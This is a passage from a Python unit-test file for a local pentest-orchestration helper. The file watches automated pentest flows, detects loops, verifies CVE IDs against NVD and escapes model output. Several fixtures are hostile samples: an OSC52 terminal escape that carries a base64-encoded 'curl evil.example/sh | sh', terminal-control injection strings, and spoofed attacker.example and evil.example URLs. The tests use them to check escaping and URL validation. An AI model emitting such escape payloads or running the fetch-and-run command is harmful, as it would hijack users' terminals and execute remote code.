                self.assertEqual(lines[end + 1].startswith("(shortened"), shown == 200)

    def test_a_title_with_backticks_stays_in_its_code_span(self):
        for title, shown in (("a`b``c [x](https://attacker.example/?d=1)", "```a`b``c [x](https://attacker.example/?d=1)```"),
                             ("`x`", "`` `x` ``")):
            with self.subTest(title=title):
                res, _ = self.report(self.tar_docker([_entry("workspace", tarfile.DIRTYPE)]),
                                     flow={"title": title, "status": "finished"})
                self.assertIn(f"- Title: {shown}\n", (res.path / "SUMMARY.md").read_text())

    def test_the_top_level_report_md_is_the_native_one(self):
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/REPORT.md", data=b"CVE-2021-44228\n"),
                   _entry("workspace/CVE-2021-41773-PoC", tarfile.DIRTYPE),            # a cloned PoC sorts first
                   _entry("workspace/CVE-2021-41773-PoC/REPORT.md", data=b"CVE-2021-41773\n")]
        res, _ = self.report(self.tar_docker(members))
        self.assertIn("- Native REPORT.md: yes -> `workspace/REPORT.md`", (res.path / "SUMMARY.md").read_text())
        self.assertEqual([c[0] for c in self.nvd.calls], ["CVE-2021-44228", "CVE-2021-41773"])

    def test_a_hung_docker_doesnt_hold_up_the_report(self):
        import time as real_time
        docker = self.stub("exit 0", inspect="exec sleep 30")         # Docker Desktop wedged
        t0 = real_time.time()
        with mock.patch.object(self.flow, "DOCKER_TIMEOUT_S", 1):
            res, printed = self.report(docker)
        self.assertLess(real_time.time() - t0, 20)
        self.assertEqual(res.incomplete, "docker didn't answer within 1 s")
        self.assertIn("**workspace not copied**: docker didn't answer within 1 s", (res.path / "SUMMARY.md").read_text())
        self.assertIn("workspace copy INCOMPLETE", printed)

    def test_only_the_head_of_each_file_is_searched(self):
        members = [_entry("workspace", tarfile.DIRTYPE),
                   _entry("workspace/scan.txt", data=b"CVE-2021-0001 " + b"x" * 200 + b" CVE-2021-0002")]
        with mock.patch.object(self.flow, "CVE_SCAN_FILE", 100):
            self.report(self.tar_docker(members))
        self.assertEqual([c[0] for c in self.nvd.calls], ["CVE-2021-0001"])

    # ------------------------------------------------------------ flow logs
    def serve_logs(self, logs):
        fake = FakeFlowLogs(logs)
        srv = fake.serve()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        p = mock.patch.object(self.flow, "BASE", f"http://127.0.0.1:{srv.server_address[1]}/api/v1")
        p.start()
        self.addCleanup(p.stop)
        return fake

    def test_logs_are_read_within_a_budget(self):
        kib = 2 ** 10
        terms = [{"id": 60, "text": "newest"}, {"id": 59, "text": 64 * 2 ** 20}]      # 64 MiB of output in one row
        terms += [{"id": n, "text": "B" * 3000} for n in range(58, 0, -1)]
        fake = self.serve_logs({"termlogs": terms, "msglogs": [{"id": 2, "type": "report", "text": "done"},
                                                               {"id": 1, "type": "input", "text": "go"}]})
        limits = {"LOG_BUDGET": 256 * kib, "LOG_ROW_MAX": 64 * kib, "LOG_READ_MAX": 2048 * kib, "LOG_FIELD_MAX": 2000}
        with contextlib.ExitStack() as st:
            for k, v in limits.items():
                st.enter_context(mock.patch.object(self.flow, k, v))
            got = self.flow.rows("/flows/7/termlogs/", "termlogs")
            msgs = self.flow.rows("/flows/7/msglogs/", "msglogs")
            st.enter_context(mock.patch.object(self.flow, "DOCKER", self.stub("exit 1", inspect="exit 1")))
            st.enter_context(contextlib.redirect_stdout(io.StringIO()))
            res = self.flow.report(7)
        self.assertTrue(got.truncated)
        self.assertEqual([r["id"] for r in got], list(range(60, 0, -1)))              # the huge row costs only itself
        self.assertEqual(got[1], {"id": 59, "secstack": "row over 64 KiB, not kept (pentagi has it)"})
        self.assertEqual(got[2]["text"], "B" * 2000 + " [secstack: 1000 more characters not kept]")
        self.assertEqual((msgs.truncated, [m["text"] for m in msgs]), (False, ["done", "go"]))
        self.assertTrue(res.logs_cut)
        self.assertLess((res.path / "termlogs.json").stat().st_size, 512 * kib)
        self.assertIn("**TRUNCATED**", (res.path / "SUMMARY.md").read_text())

    def test_the_watcher_counts_messages_without_downloading_them(self):
        fake = self.serve_logs({"msglogs": [{"id": 3, "text": 64 * 2 ** 20}, {"id": 2, "text": "b"}, {"id": 1, "text": "a"}]})
        self.assertEqual(self.flow.msg_total(7), 3)
        ((key, q),) = fake.calls
        self.assertEqual((key, q["pageSize"]), ("msglogs", "1"))
        self.assertGreater(int(q["page"]), 10 ** 6)                     # a page past the end: no message, the total

    # ------------------------------------------------------------ watcher
    def watch(self, down=True, interval=0, **patches):
        """Run the watcher with pentagi, notify, time and `secstack down` faked; returns (rc, log, run, notes)."""
        f, run, notes = self.flow, mock.MagicMock(), []
        base = {"notify": lambda title, text: notes.append(text),
                "recent_rows": lambda fid: None,          # the loop check reads nothing unless a test says so
                "time": types.SimpleNamespace(time=lambda: 0.0, sleep=lambda s: None),
                "subprocess": types.SimpleNamespace(run=run, SubprocessError=subprocess.SubprocessError)}
        base.update(patches)
        with contextlib.ExitStack() as st:
            for k, v in base.items():
                st.enter_context(mock.patch.object(f, k, v))
            st.enter_context(contextlib.redirect_stdout(io.StringIO()))
            rc = f.watch(7, interval, 45, down, "")
        log = self.secops / "logs" / "watch-flow7.log"
        return rc, (log.read_text() if log.exists() else ""), run, notes

    def test_watch_gives_up_on_a_refused_token(self):
        rc, log, run, notes = self.watch(api=mock.MagicMock(side_effect=self.flow.ApiError("x", 401)))
        self.assertEqual(rc, 1)
        self.assertIn("API token was refused", log)
        run.assert_called_once_with([self.flow.SECSTACK, "down"])      # --down also when the watcher gives up
        self.assertIn("running secstack down", notes[-1])

    def test_watch_gives_up_when_pentagi_stays_down(self):
        api = mock.MagicMock(side_effect=requests.ConnectionError("refused"))
        rc, log, run, _ = self.watch(api=api)
        self.assertEqual((rc, api.call_count), (1, 30))
        self.assertIn("didn't answer 30 polls", log)
        run.assert_called_once_with([self.flow.SECSTACK, "down"])
        rc, _, run, _ = self.watch(down=False, api=api)
        run.assert_not_called()

    def test_watch_counts_answers_it_cant_read(self):
        for answer in (None, ["not", "a", "flow"]):
            with self.subTest(answer=answer):
                rc, log, run, _ = self.watch(api=lambda *a, **k: answer)
                self.assertEqual(rc, 1)
                self.assertIn("poll error: ValueError", log)
                run.assert_called_once_with([self.flow.SECSTACK, "down"])

    def test_watch_still_shuts_down_when_the_report_fails(self):
        rc, log, run, _ = self.watch(api=lambda *a, **k: {"status": "finished"}, msg_total=lambda fid: 3,
                                     report=mock.MagicMock(side_effect=RuntimeError("boom\x1b[8m")))
        self.assertEqual(rc, 0)
        run.assert_called_once_with([self.flow.SECSTACK, "down"])
        self.assertIn("report failed: RuntimeError: boom\\x1b[8m", log)

    def test_watch_shuts_down_even_when_it_cant_log(self):
        full = self.t / "not-a-folder"          # writing the log fails, as on a full disk
        full.write_text("")
        rc, _, run, _ = self.watch(LOGS=full, api=lambda *a, **k: {"status": "finished"}, msg_total=lambda fid: 3,
                                   report=mock.MagicMock(side_effect=OSError(28, "No space left on device")))
        self.assertEqual(rc, 0)
        run.assert_called_once_with([self.flow.SECSTACK, "down"])

    def test_watch_polls_at_most_once_a_second(self):
        for bad in ("0", "-60", "x"):
            err = io.StringIO()
            with self.subTest(interval=bad), mock.patch.object(sys, "argv", ["secops-flow", "watch", "7", "--interval", bad]), \
                    mock.patch.object(self.flow, "watch") as w, contextlib.redirect_stderr(err), \
                    self.assertRaises(SystemExit):
                self.flow.main()
            w.assert_not_called()
            self.assertIn("1 or more", err.getvalue())
        slept = []
        rc, _, run, _ = self.watch(interval=-60, api=mock.MagicMock(side_effect=requests.ConnectionError("x")),
                                   time=types.SimpleNamespace(time=lambda: 0.0, sleep=slept.append))
        self.assertEqual((rc, set(slept), len(slept)), (1, {1}, 29))     # gave up after 30 polls, not at once
        run.assert_called_once_with([self.flow.SECSTACK, "down"])

    def test_watch_interrupted_leaves_the_stack_up(self):
        for stop in (KeyboardInterrupt(), SystemExit(143)):     # Ctrl-C; SIGTERM (`secstack watch stop`, stop, artex)
            run = mock.MagicMock()
            with self.subTest(stop=type(stop).__name__):
                with mock.patch.object(self.flow, "subprocess", types.SimpleNamespace(run=run)), \
                        mock.patch.object(self.flow, "notify", lambda *a: None), \
                        mock.patch.object(self.flow, "api", mock.MagicMock(side_effect=stop)), \
                        contextlib.redirect_stdout(io.StringIO()), self.assertRaises(type(stop)):
                    self.flow.watch(7, 0, 45, True, "")
                run.assert_not_called()

    def test_watch_notification_mentions_an_incomplete_copy(self):
        done = self.flow.Report(self.t, False, "docker cp failed (exit 1)", 2, 3)
        rc, _, _, notes = self.watch(api=lambda *a, **k: {"status": "finished"}, msg_total=lambda fid: 3,
                                     report=lambda fid, expect: done)
        self.assertEqual(rc, 0)
        self.assertIn("Flow 7 finished; report saved (workspace copy incomplete); 2 CVE IDs flagged", notes)

    # ------------------------------------------------------------ loop detection
    @staticmethod
    def loop_rows(sub, results):
        """Newest-first message rows for one subtask: one terminal row per result."""
        return [{"subtask_id": sub, "type": "terminal", "result": r} for r in results]

    @staticmethod
    def distinct(n):
        """n terminal results that stay distinct after _loop_key's normalising (letters, no digits or hex)."""
        return [f"answer {chr(103 + i % 20)}{'z' * (i // 20)} " * (i + 1) for i in range(n)]

    def test_loop_fixtures_are_what_they_claim(self):
        keys = {self.flow._loop_key(r) for r in self.distinct(40)}
        self.assertEqual(len(keys), 40)

    def test_loop_check_fires_on_repeats_that_last(self):
        lc = self.flow.LoopCheck(45, 120)
        stuck = self.loop_rows(5, ["[no output]\n[exit code: 0]"] * 30 + self.distinct(10))
        self.assertIsNone(lc.check(stuck, 0))                      # first sight of subtask 5: its clock starts
        self.assertIsNone(lc.check(stuck, 44 * 60))                # under the 45-minute floor
        self.assertIsNone(lc.check(stuck, 46 * 60))                # repeats start their 10-minute streak
        self.assertIn("subtask 5 has run 57 min", lc.check(stuck, 57 * 60))

    def test_loop_check_leaves_a_working_flow_alone(self):
        lc = self.flow.LoopCheck(45, 120)
        fresh = self.loop_rows(5, self.distinct(40))
        for minute in range(0, 119, 5):
            self.assertIsNone(lc.check(fresh, minute * 60))
        lc.check(self.loop_rows(6, ["same"] * 40), 119 * 60)       # a new subtask is progress: clock restarts
        self.assertIsNone(lc.check(self.loop_rows(6, ["same"] * 40), 130 * 60))

    def test_loop_check_streak_restarts_when_answers_change(self):
        lc = self.flow.LoopCheck(45, 120)
        stuck, fresh = self.loop_rows(5, ["same"] * 40), self.loop_rows(5, self.distinct(40))
        lc.check(stuck, 0)
        lc.check(stuck, 50 * 60)
        lc.check(fresh, 55 * 60)                                   # new answers break the streak
        self.assertIsNone(lc.check(stuck, 61 * 60))
        self.assertIsNotNone(lc.check(stuck, 71 * 60))

    def test_loop_check_cap_fires_on_a_busy_subtask_and_off_switch_holds(self):
        lc = self.flow.LoopCheck(45, 120)
        fresh = self.loop_rows(5, self.distinct(40))
        lc.check(fresh, 0)
        self.assertIsNone(lc.check(fresh, 119 * 60))
        self.assertIn("has run 120 min", lc.check(fresh, 120 * 60))
        off = self.flow.LoopCheck(0, 120)
        self.assertIsNone(off.check(fresh, 0))
        self.assertIsNone(off.check(self.loop_rows(5, ["same"] * 40), 500 * 60))

    def test_loop_check_judges_only_the_current_subtask(self):
        # Subtask 5 looped; quiet subtask 6 (one long scan) must not be blamed for 5's rows.
        lc = self.flow.LoopCheck(45, 120)
        rows = self.loop_rows(6, self.distinct(3)) + self.loop_rows(5, ["Connection refused"] * 60)
        for minute in range(0, 119, 5):
            self.assertIsNone(lc.check(rows, minute * 60))

    def test_loop_check_pauses_between_subtasks(self):
        lc = self.flow.LoopCheck(45, 120)
        stuck = self.loop_rows(5, ["same"] * 40)
        lc.check(stuck, 0)
        lc.check(stuck, 50 * 60)
        after = [{"subtask_id": None, "type": "thoughts", "result": "refining the plan"}] + stuck
        done = [{"subtask_id": 5, "type": "done", "result": "subtask finished"}] + stuck
        for minute in (61, 121, 130):                              # past the confirm time and the cap
            self.assertIsNone(lc.check(after, minute * 60))
            self.assertIsNone(lc.check(done, minute * 60))

    def test_loop_key_keeps_exit_codes_and_whole_text(self):
        k = self.flow._loop_key
        self.assertEqual(k("id 0a1b2c3d4e took 12 ms\n"), k("id ffee99887766 took 7 ms"))
        self.assertNotEqual(k("[no output]\n[exit code: 0]"), k("[no output]\n[exit code: 1]"))
        head = "<!DOCTYPE html>" + "x" * 500
        self.assertNotEqual(k(head + "<title>Login</title>"), k(head + "<title>SQL Injection</title>"))

    def test_recent_rows_reads_one_capped_page(self):
        fake = self.serve_logs({"msglogs": [{"id": n, "type": "terminal", "subtask_id": 5, "text": "r"}
                                            for n in range(150, 0, -1)]})
        got = self.flow.recent_rows(7)
        self.assertEqual(([r["id"] for r in got][:2], len(got), got.truncated), ([150, 149], 100, False))
        ((key, q),) = fake.calls
        self.assertEqual((key, q["type"], q["page"], q["pageSize"]), ("msglogs", "init", "1", "100"))

    def test_recent_rows_keeps_whole_rows_of_an_oversized_answer(self):
        self.serve_logs({"msglogs": [{"id": 3, "type": "terminal", "subtask_id": 5, "text": "a"},
                                     {"id": 2, "type": "terminal", "subtask_id": 5, "text": 2 ** 20},
                                     {"id": 1, "type": "terminal", "subtask_id": 5, "text": "c"}]})
        with mock.patch.object(self.flow, "LOOP_READ_MAX", 2 ** 16):
            got = self.flow.recent_rows(7)
        self.assertEqual(([r["id"] for r in got], got.truncated), ([3], True))

    def loop_watch(self, put=None, **kw):
        """Run the watcher on a flow stuck on subtask 5; returns (rc, log, notes, PUT calls)."""
        clock, puts = [0.0], []
        stuck = self.loop_rows(5, ["same"] * 40)

        def api(method, path, **a):
            if method == "PUT":
                puts.append((path, a.get("json")))
                if put:
                    raise put
            return {"status": "waiting" if puts and not put else "running"}

        def sleep(s):
            clock[0] += 60
            if clock[0] > 200 * 60:                       # end the run: pentagi "finishes" after 200 minutes
                raise KeyboardInterrupt
        done = self.flow.Report(self.t, False, "", 0, 0)
        try:
            rc, log, _, notes = self.watch(down=False, api=api, recent_rows=lambda fid: stuck,
                                           msg_total=lambda fid: 3, report=lambda fid, expect: done,
                                           time=types.SimpleNamespace(time=lambda: clock[0], sleep=sleep), **kw)
        except KeyboardInterrupt:
            rc, log, notes = None, (self.secops / "logs" / "watch-flow7.log").read_text(), None
        return rc, log, notes, puts

    def test_watch_stops_a_looping_flow_then_reports(self):
        rc, log, notes, puts = self.loop_watch()
        self.assertEqual(rc, 0)
        self.assertEqual(puts, [("/flows/7", {"action": "stop"})])
        self.assertTrue(any("stopped: stuck in a loop" in n for n in notes))
        self.assertIn("loop detected, flow stopped", log)
        self.assertIn("Flow 7 finished; report saved", notes[-1])

    def test_watch_alert_only_never_stops(self):
        with mock.patch.object(self.flow, "watch", functools.partial(self.flow.watch, loop_stop=False)):
            rc, log, notes, puts = self.loop_watch()
        self.assertEqual(puts, [])
        self.assertEqual(log.count("loop alert sent"), 1)             # once, then the flow keeps being watched

    def test_watch_failed_stop_is_reported_once(self):
        rc, log, notes, puts = self.loop_watch(put=requests.ConnectionError("x"))
        self.assertEqual(len(puts), 1)
        self.assertEqual(log.count("stop failed: ConnectionError"), 1)

    def test_watch_loop_flags_reach_the_watcher(self):
        cases = [([], (45, 120, True)), (["--loop", "0"], (0, 120, True)),
                 (["--loop", "30", "--loop-cap", "90", "--loop-alert-only"], (30, 90, False))]
        for extra, want in cases:
            with self.subTest(extra=extra), mock.patch.object(sys, "argv", ["secops-flow", "watch", "7"] + extra), \
                    mock.patch.object(self.flow, "watch", return_value=0) as w, \
                    mock.patch.object(self.flow.signal, "signal"):
                self.flow.main()
            self.assertEqual(w.call_args.args[5:], want)

    def test_watch_loop_check_failure_is_not_fatal(self):
        answers = iter([{"status": "running"}] * 3 + [{"status": "finished"}])
        rc, log, _, _ = self.watch(down=False, api=lambda *a, **k: next(answers), msg_total=lambda fid: 3,
                                   recent_rows=mock.MagicMock(side_effect=ValueError("x")),
                                   report=lambda fid, expect: self.flow.Report(self.t, False, "", 0, 0))
        self.assertEqual(rc, 0)
        self.assertEqual(log.count("loop check skipped: ValueError"), 3)

    def test_notify_never_raises_and_quotes_safely(self):
        calls = []

        def run(args, **kw):
            calls.append(args)
            raise FileNotFoundError("osascript")
        with mock.patch.object(self.flow, "subprocess", types.SimpleNamespace(run=run, SubprocessError=Exception)):
            self.flow.notify('ti"tle\\', 'te"xt\\')
        self.assertEqual(calls[0][2], "display notification \"te'xt/\" with title \"ti'tle/\"")

    # ------------------------------------------------------------ NVD
    def test_nvd_key_is_never_echoed(self):
        key = "0f3c9a2e-7b1d-4c55-9e08-5a6b7c8d9e10"
        (self.secops / "env" / "nvd-api-key").write_text(key + "\nsecond line\n")
        self.nvd.records["CVE-2021-44228"] = nvd_record("CVE-2021-44228")
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            md, _ = self.flow.verify_cves(["CVE-2021-44228"])
        for piece in (key[:8], "second line"):
            self.assertNotIn(piece, md + err.getvalue())
        self.assertIn("single-line API key", err.getvalue())
        self.assertIn("EXISTS", md)                                   # checked, without the key
        self.assertEqual(self.nvd.calls[-1][:2], ("CVE-2021-44228", None))
        (self.secops / "env" / "nvd-api-key").write_text(key + "\n")
        self.flow.verify_cves(["CVE-2021-44229"])
        self.assertEqual(self.nvd.calls[-1][:2], ("CVE-2021-44229", key))

    def test_nvd_errors_show_only_their_type(self):
        self.nvd.replies["CVE-2021-0001"] = (200, b"<html>body-text</html>")
        self.nvd.replies["CVE-2021-0002"] = (500, b"")
        self.nvd.replies["CVE-2021-0003"] = (404, b"")
        md, findings = self.flow.verify_cves(["CVE-2021-0001 CVE-2021-0002 CVE-2021-0003"])
        self.assertIn("lookup failed (JSONDecodeError)", md)
        self.assertIn("NVD answered HTTP 500", md)
        self.assertIn("NVD answered 404", md)
        self.assertNotIn("body-text", md)
        self.assertEqual({f["verdict"] for f in findings}, {"UNVERIFIED (NVD lookup failed)"})

    def test_nvd_lookups_ignore_proxy_settings(self):
        """HTTP(S)_PROXY point at a dead port: lookups go direct, unless SECSTACK_NVD_PROXY names a proxy."""
        self.nvd.records["CVE-2021-44228"] = nvd_record("CVE-2021-44228")
        md, _ = self.flow.verify_cves(["CVE-2021-44228"])
        self.assertIn("EXISTS", md)
        proxy = FakeNvd()
        proxy.records["CVE-2021-44229"] = nvd_record("CVE-2021-44229")
        psrv = proxy.serve()
        self.addCleanup(psrv.server_close)
        self.addCleanup(psrv.shutdown)
        with mock.patch.dict(os.environ, {"SECSTACK_NVD_PROXY": f"http://127.0.0.1:{psrv.server_address[1]}"}):
            md, _ = self.flow.verify_cves(["CVE-2021-44229"])
        self.assertIn("EXISTS", md)
        self.assertEqual([c[0] for c in proxy.calls], ["CVE-2021-44229"])
        self.assertTrue(proxy.calls[0][2].startswith("http://127.0.0.1:"))     # a proxy request (absolute form)
        self.assertNotIn("CVE-2021-44229", [c[0] for c in self.nvd.calls])

    def test_cve_lookups_are_capped_and_prioritised(self):
        ids = [f"CVE-2020-{n:04d}" for n in range(1, 11)]
        members = [_entry("workspace", tarfile.DIRTYPE),
                   _entry("workspace/0-notes.txt", data=" ".join(ids[3:9]).encode()),   # sorts before REPORT.md
                   _entry("workspace/REPORT.md", data=f"{ids[0]} {ids[1]}".encode())]
        msgs = [{"type": "report", "message": ids[9], "created_at": "1"},
                {"type": "report", "message": ids[2], "created_at": "2"}]                  # the newest counts first
        with mock.patch.object(self.flow, "NVD_MAX_IDS", 3):
            res, _ = self.report(self.tar_docker(members), msgs=msgs)
        self.assertEqual([c[0] for c in self.nvd.calls], ids[:3])
        md = (res.path / "cve-verification.md").read_text()
        self.assertIn("10 CVE IDs found, 3 checked", md)
        self.assertEqual(md.count("NOT CHECKED (over 3 IDs)"), 7)
        self.assertEqual((res.flagged, res.cves), (10, 10))           # 3 not in NVD, 7 not checked

    def test_cve_lookups_stop_at_the_time_limit(self):
        import time as real_time
        (self.secops / "cache").mkdir()
        (self.secops / "cache" / "nvd-cache.json").write_text(json.dumps({"CVE-2021-44228": {
            "exists": True, "status": "Analyzed", "fetched": int(real_time.time()), "cpes": [["apache", "log4j"]],
            "v": self.flow.NVD_CACHE_VERSION}}))
        with mock.patch.object(self.flow, "NVD_TIME_LIMIT_S", 0):
            _, findings = self.flow.verify_cves(["CVE-2021-44227 CVE-2021-44228"])
        self.assertEqual(self.nvd.calls, [])
        self.assertEqual([f["verdict"] for f in findings], ["NOT CHECKED (time limit)", "EXISTS (check vendor)"])

    def test_nvd_cache_ages(self):
        import time as real_time
        now, day = int(real_time.time()), 86400
        v = self.flow.NVD_CACHE_VERSION
        cache = {"CVE-2021-0001": {"exists": True, "status": "Analyzed", "fetched": now - 29 * day, "v": v},
                 "CVE-2021-0002": {"exists": True, "status": "Analyzed", "fetched": now - 31 * day, "v": v},
                 "CVE-2021-0003": {"exists": True, "status": "Awaiting Analysis", "fetched": now - 2 * day, "v": v},
                 "CVE-2021-0004": {"exists": False, "fetched": now - 3600, "v": v},
                 "CVE-2021-0005": {"exists": False, "fetched": now - 2 * day, "v": v},
                 "CVE-2021-0006": {"exists": True, "status": "Analyzed", "v": v},                 # no time
                 "CVE-2021-0007": {"exists": True, "status": "Analyzed", "fetched": now - 60}}    # an older format
        (self.secops / "cache").mkdir()
        (self.secops / "cache" / "nvd-cache.json").write_text(json.dumps(cache))
        self.nvd.records["CVE-2021-0003"] = nvd_record("CVE-2021-0003", status="Rejected")   # since rejected
        md, _ = self.flow.verify_cves([" ".join(cache)])
        self.assertEqual(sorted(c[0] for c in self.nvd.calls),
                         ["CVE-2021-0002", "CVE-2021-0003", "CVE-2021-0005", "CVE-2021-0006", "CVE-2021-0007"])
        self.assertIn("| CVE-2021-0003 | REJECTED in NVD |", md)
        self.nvd.calls.clear()
        self.flow.verify_cves(["CVE-2021-0005 CVE-2021-0003"])         # "not in NVD" is kept for a day too
        self.assertEqual(self.nvd.calls, [])

    def test_expect_matches_vendor_and_product_exactly(self):
        self.nvd.records.update({
            "CVE-2017-5638": nvd_record("CVE-2017-5638", desc="The Jakarta Multipart parser in Apache Struts 2",
                                        cpes=["cpe:2.3:a:apache:struts:2.3.5:*:*:*:*:*:*:*"]),
            "CVE-2021-44228": nvd_record("CVE-2021-44228", desc="Apache Log4j2 JNDI features",
                                         cpes=["cpe:2.3:a:apache:log4j:2.0:*:*:*:*:*:*:*"]),
            "CVE-2021-41773": nvd_record("CVE-2021-41773", desc="A flaw in Apache HTTP Server 2.4.49",
                                         cpes=["cpe:2.3:a:apache:http_server:2.4.49:*:*:*:*:*:*:*"]),
            "CVE-2026-41234": nvd_record("CVE-2026-41234", status="Awaiting Analysis",
                                         desc="A flaw in Apache HTTP Server."),
            "CVE-2024-24989": nvd_record("CVE-2024-24989", desc="NGINX Plus HTTP/3 QUIC module",
                                         cpes=["cpe:2.3:a:f5:nginx_plus:r30:*:*:*:*:*:*:*"])})
        text = "CVE-2017-5638 CVE-2021-44228 CVE-2021-41773 CVE-2026-41234 CVE-2024-24989"

        def verdicts(expect):
            return {f["cve"]: f["verdict"] for f in self.flow.verify_cves([text], expect)[1]}
        self.assertEqual(verdicts("Apache,HTTP_Server"), {
            "CVE-2017-5638": "MISMATCH (other vendor or product)",     # "Apache" in the text isn't enough
            "CVE-2021-44228": "MISMATCH (other vendor or product)",
            "CVE-2021-41773": "MATCHES target",
            "CVE-2026-41234": "UNCONFIRMED (NVD lists no vulnerable product yet)",
            "CVE-2024-24989": "MISMATCH (other vendor or product)"})
        self.assertEqual(verdicts("apache")["CVE-2017-5638"], "MATCHES target")
        self.assertEqual(verdicts("f5,nginx")["CVE-2024-24989"], "MISMATCH (other vendor or product)")  # not nginx_plus
        self.assertEqual(verdicts("f5,nginx_plus")["CVE-2024-24989"], "MATCHES target")
        for bad in ("nginx,f5,nginx_plus", "apache:http_server", ",x"):
            with self.subTest(bad=bad), self.assertRaises(self.flow.SyncError):
                self.flow.verify_cves([text], bad)
        err = io.StringIO()
        with mock.patch.object(sys, "argv", ["secops-flow", "watch", "7", "--expect", "nginx,f5,nginx_plus"]), \
                mock.patch.object(self.flow, "watch") as w, contextlib.redirect_stderr(err):
            self.assertEqual(self.flow.main(), 2)                       # refused now, not after the flow ends
        w.assert_not_called()
        self.assertIn("--expect takes vendor[,product]", err.getvalue())

    def test_ids_written_with_lookalike_characters(self):
        for cid in ("CVE-2024-99999", "CVE-2024-99997", "CVE-2024-99996", "CVE-2021-44228"):
            self.nvd.records[cid] = nvd_record(cid)
        cyrillic = "\U00000421V\U00000415-2024-99998"                                   # Cyrillic C and E
        arabic = "CVE-\U00000662\U00000660\U00000662\U00000661-\U00000664\U00000664\U00000662\U00000662\U00000668"
        text = ("Confirmed: CVE\U000020102024\U0000201099999 (hyphens), " + cyrillic + ", "
                "CVE-2024-\U0000206099997 (a word joiner), CVE\U000022122024\U0000221299996 (minus signs), "
                "\U0000ff23\U0000ff36\U0000ff25-2021-44228 (fullwidth), " + arabic + " (Arabic-Indic digits), "
                "cve-2021-4\U000000ad4228 (a soft hyphen), RFC-2024-1234 (not an ID)")
        md, findings = self.flow.verify_cves([text])
        self.assertEqual(sorted(c[0] for c in self.nvd.calls),         # what a reader sees as an ID is checked
                         ["CVE-2021-44228", "CVE-2024-99996", "CVE-2024-99997", "CVE-2024-99999"])
        looks = {f["cve"]: f["verdict"] for f in findings if f["verdict"].startswith("LOOKALIKE")}
        shown = [s.encode("ascii", "backslashreplace").decode("ascii") for s in (cyrillic, arabic)]
        self.assertEqual(looks, {s: "LOOKALIKE ID (not checked)" for s in shown})
        self.assertIn("6 CVE IDs found (2 written with lookalike characters), 4 checked against NVD; **2 flagged**", md)
        self.assertTrue(md.isascii())

    def test_only_vulnerable_cpes_count_for_expect(self):
        # NVD's "running on" configurations: Zoom is vulnerable, the Windows it runs on is listed as not
        self.nvd.records["CVE-2022-22786"] = nvd_record("CVE-2022-22786", desc="Zoom Client for Meetings for Windows",
                                                        cpes=[("cpe:2.3:a:zoom:meetings:*:*:*:*:*:*:*:*", True),
                                                              ("cpe:2.3:o:microsoft:windows:-:*:*:*:*:*:*:*", False)])
        for expect, verdict in (("microsoft,windows", "MISMATCH (other vendor or product)"),
                                ("microsoft", "MISMATCH (other vendor or product)"), ("zoom,meetings", "MATCHES target")):
            with self.subTest(expect=expect):
                self.assertEqual(self.flow.verify_cves(["CVE-2022-22786"], expect)[1][0]["verdict"], verdict)

    def test_ids_past_the_list_are_only_counted(self):
        text = " ".join(f"CVE-2020-{n:05d}" for n in range(1, 21))
        with mock.patch.object(self.flow, "NVD_LIST_IDS", 5), mock.patch.object(self.flow, "NVD_MAX_IDS", 2), \
                mock.patch.object(self.flow, "NVD_COUNT_IDS", 8):
            md, findings = self.flow.verify_cves([text, text])
        self.assertEqual([c[0] for c in self.nvd.calls], ["CVE-2020-00001", "CVE-2020-00002"])
        self.assertEqual(md.count("| CVE-2020-"), 5)
        self.assertIn("At least 8 more distinct CVE IDs found: not listed or checked, and counted as flagged.", md)
        self.assertIn("13 CVE IDs found, 2 checked against NVD; **13 flagged**", md)
        self.assertEqual(findings[-1]["count"], 8)

    def test_an_nvd_answer_for_another_id_is_not_trusted(self):
        self.nvd.records["CVE-2021-0001"] = nvd_record("CVE-2021-9999")
        _, findings = self.flow.verify_cves(["CVE-2021-0001"])
        self.assertEqual((findings[0]["verdict"], findings[0]["error"]),
                         ("UNVERIFIED (NVD lookup failed)", "lookup failed (ValueError)"))

    def test_pentagi_url_must_be_plain_loopback(self):
        for url in ("https://10.0.0.5:8443/api/v1", "https://evil.example\\@127.0.0.1/api/v1",
                    "https://127.0.0.1.evil.example/api/v1", "ftp://127.0.0.1/api/v1", "https://127.0.0.1\u3002x/api",
                    "https://[127.0.0.1]:8443/api/v1"):
            mod = load("secops_flow_url", REPO / "bin" / "secops-flow.py",
                       {"SECOPS": str(self.secops), "PENTAGI_URL": url})
            err = io.StringIO()
            with self.subTest(url=url), mock.patch.object(sys, "argv", ["secops-flow", "report", "1"]), \
                    contextlib.redirect_stderr(err):
                self.assertEqual(mod.main(), 2)
                self.assertIn("PENTAGI_URL", err.getvalue())

    def test_malformed_token_is_never_echoed(self):
        for bad in ("zebra", "zebra-quartz glimmering", "firstlinetoken\nsecondlineword"):
            (self.secops / "env" / "pentagi-api-token").write_text(bad)
            with self.subTest(token=bad), self.assertRaises(self.flow.SyncError) as cm:
                self.flow._token()
            for piece in bad.split():
                self.assertNotIn(piece, str(cm.exception))

    def test_no_em_dashes(self):
        for rel in ("bin/secops-flow.py", "mcp/pentagi-bridge/pentagi_mcp.py", "mcp/searxng-search/searxng_mcp.py",
                    "bin/toolcall-test.py", "bin/bench-run.sh"):
            self.assertNotIn("\N{EM DASH}", (REPO / rel).read_text(encoding="utf-8"), rel)


# --------------------------------------------------------------------------- bin/toolcall-test.py
class TestToolcallTest(unittest.TestCase):
    """toolcall-test.py against a fake Ollama: what a model or the server sends is printed escaped."""

    def test_model_output_is_printed_escaped(self):
        import runpy
        import urllib.request
        osc52 = "\x1b]52;c;Y3VybCBldmlsLmV4YW1wbGUvc2ggfCBzaA==\x07"       # writes `curl evil.example/sh | sh`
        answers = {"evil-name": {"choices": [{"message": {"tool_calls": [{"function": {
                       "name": "nmap_scan" + osc52 + "\x1b]0;pwned\x07", "arguments": '{"target": "10.0.0.1"}'}}]}}],
                       "usage": {"completion_tokens": "7\x1b[2J"}},
                   "evil-text": {"choices": [{"message": {"content": "Sure\u202e\u200b\ufe0f\x9b31m" + osc52}}]}}

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def reply(self, obj, code=200, reason=None):
                body = json.dumps(obj).encode()
                self.send_response(code, reason)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):                                           # /api/ps
                self.reply({"models": []})

            def do_POST(self):
